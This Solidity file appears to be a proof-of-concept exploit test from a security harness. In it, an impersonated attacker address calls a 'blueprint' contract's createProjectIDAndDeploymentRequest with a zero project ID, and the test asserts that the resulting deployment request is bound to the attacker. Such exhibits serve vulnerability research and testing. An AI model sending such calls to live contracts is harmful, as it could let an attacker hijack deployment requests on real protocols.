// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_110_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 zeroId = bytes32(0);
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndDeploymentRequest.selector,
            zeroId,
            proposal,
            serverURL
        );

        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(data);
        assertTrue(ok, "zero projectId deployment request should succeed");

        bytes32 requestID = abi.decode(ret, (bytes32));
        assertTrue(requestID != bytes32(0), "requestID should be non-zero");
        assertEq(
            blueprint.getLatestDeploymentRequestID(attacker),
            requestID,
            "latest deployment request not bound to attacker"
        );
    }
}
